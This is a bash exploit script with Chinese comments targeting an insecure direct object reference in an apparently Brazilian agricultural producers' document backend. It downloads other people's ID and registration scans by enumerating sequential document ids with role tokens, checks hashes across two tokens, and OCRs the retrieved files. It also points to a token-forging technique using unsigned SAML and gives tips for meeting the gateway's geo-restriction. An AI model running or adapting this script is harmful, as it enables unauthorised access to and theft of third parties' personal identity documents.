#!/bin/bash
# Agro produtores/backend GED 文档对象级授权缺失（IDOR）：
# 任意业务角色 token 按自增 id 下载他人证件/登记类扫描件原始字节。
# 依赖：curl、md5sum、file、xxd（可选 tesseract/strings）。
# 出口必须在目标所在国家（本例 region-BR）；请求间隔 >=5s；只读、勿全量拖库。
# token 获取（无签名 SAML + 裸 CPF NameID -> 业务角色）见 kb 1778；本脚本从"已有角色 token"开始。

APP="${APP:-https://<AGRO_HOST>}"        # 例：https://agro.<domain>
B="$APP/produtores/backend"
TOK_A="${TOK_A:?CPF_A 换出的角色 token}"
TOK_B="${TOK_B:?另一枚不同 CPF 换出的角色 token（做反伪造对照）}"
TOK0="${TOK0:-}"                          # 可选：0-role client_credentials token，做角色门对照
# 若网关要求消费方身份头，取消下一行注释（本例 documentos 仅 Bearer 即可）
# H_ID=(-H 'identidade: <consumer_id>' -H 'intencao: <intent>')

IDS="${IDS:-2471 2473 2491 2492}"

get() { # get <token> <id> <outfile>
  curl -sS --noproxy '*' -m 40 \
    -D "h_$3.txt" -o "$3" \
    -w "id=$2 code=%{http_code} size=%{size_download} type=%{content_type}\n" \
    -H "Authorization: Bearer $1" "${H_ID[@]}" "$B/v1/documentos/$2"
}

echo '== 1) 门基线：匿名 =='
for ID in $IDS; do
  curl -sS --noproxy '*' -m 40 -o /dev/null \
    -w "anon id=$ID code=%{http_code} size=%{size_download}\n" "$B/v1/documentos/$ID"
  sleep 5
done
# 期望：401 / 0B

if [ -n "$TOK0" ]; then
  echo '== 1b) 0-role token（角色门对照）=='
  curl -sS --noproxy '*' -m 40 -o b_0role.json \
    -w '0role code=%{http_code} size=%{size_download}\n' \
    -H "Authorization: Bearer $TOK0" "$B/v1/documentos/${IDS%% *}"
  cat b_0role.json; echo
  # 期望：403 {"status":"FORBIDDEN","mensagem":"Acesso negado"}
  sleep 5
fi

echo '== 2) token A 取证 =='
for ID in $IDS; do
  get "$TOK_A" "$ID" "fA_$ID.bin"
  file "fA_$ID.bin"
  xxd -l 4 "fA_$ID.bin" 2>/dev/null     # JPEG: ffd8ffe0 / PDF: 25504446 / 文本流: 2020...
  md5sum "fA_$ID.bin"
  sleep 5
done
# 判据：200 + application/octet-stream + 非零字节；内容为第三方客户证件/登记扫描件
# 打不开/想看内容：
#   tesseract fA_2473.bin - -l por --psm 3 | head -40      # 扫描件 OCR
#   strings -a fA_2471.bin | head -40                      # 文本流（PDF/笔记）

echo '== 3) 反伪造：token B（不同 CPF）重取同批 id =='
for ID in $IDS; do
  get "$TOK_B" "$ID" "fB_$ID.bin"
  sleep 5
done
echo '-- md5 对比（必须逐条全等）--'
for ID in $IDS; do
  a=$(md5sum "fA_$ID.bin" | cut -d' ' -f1)
  b=$(md5sum "fB_$ID.bin" | cut -d' ' -f1)
  [ "$a" = "$b" ] && v=EQUAL || v=DIFF
  printf 'id=%-6s A=%s B=%s %s\n' "$ID" "$a" "$b" "$v"
done
# 三条同时成立才定性为 IDOR：
#   (a) token B 仍 200；
#   (b) md5 与 token A 逐条全等；
#   (c) 文件内姓名/CPF 不等于两个 token 的 sub/name（内容与请求者无关）。
# 仅 200 / 仅大小非零不够 —— 可能是本人数据或占位件。

echo '== 4) 枚举（小整数 id，低频）=='
for ID in $(seq "${SEQ_START:-2460}" "${SEQ_END:-2500}"); do
  printf 'probe %-6s ' "$ID"
  curl -sS --noproxy '*' -m 40 -o /dev/null \
    -w '%{http_code} %{size_download}\n' -H "Authorization: Bearer $TOK_A" "$B/v1/documentos/$ID"
  sleep 5
done
# 200 + octet-stream 即存在且可读；404 = 不存在；200 但内容为 "TesteTeste" 类占位属非固定 demo。

# 失败对照：
#   403 AkamaiGHost HTML            -> 出口不在目标国
#   403 FORBIDDEN Acesso negado     -> token 无业务角色（检查 NameID 是否裸 CPF）
#   401 / 0B                        -> 缺 Authorization，或网关要求 identidade/intencao 头
#   200 但 JSON 错误体 / 0B         -> 该 id 无文件，换 id